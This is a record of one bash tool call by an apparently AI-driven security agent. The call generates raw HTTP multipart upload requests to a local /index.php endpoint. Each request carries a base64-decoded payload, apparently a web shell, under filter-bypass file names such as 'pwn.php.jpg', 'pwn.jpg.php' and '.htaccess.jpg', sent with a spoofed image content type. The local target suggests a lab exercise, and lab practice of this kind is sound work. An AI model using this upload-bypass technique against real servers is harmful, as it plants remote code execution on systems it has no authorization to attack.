# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 \u003c\u003c 'EOF'\nimport base64\nb64=open('/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/shell2_b64.txt').read().strip()\nfor name in ['pwn.php.jpg','pwn.jpg.php','.htaccess.jpg','shell.pjpeg']:\n    bound='BOUNDARY12345'\n    part=(f'--{bound}\\r\\nContent-Disposition: form-data; name=\"userfile\"; filename=\"{name}\"\\r\\nContent-Type: image/jpeg\\r\\n\\r\\n').encode()\n    part+=base64.b64decode(b64)+f'\\r\\n--{bound}--\\r\\n'.encode()\n    open(f'/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/up_{name.replace(\".\",\"_\")}.txt','wb').write(\n      b'POST /index.php HTTP/1.1\\r\\nHost: 127.0.0.1:32863\\r\\nContent-Type: multipart/form-data; boundary='+bound.encode()+b'\\r\\nContent-Length: '+str(len(part)).encode()+b'\\r\\n\\r\\n'+part)\nprint('ok')\nEOF"},"identifier":"build_name_variant_packets"}
```

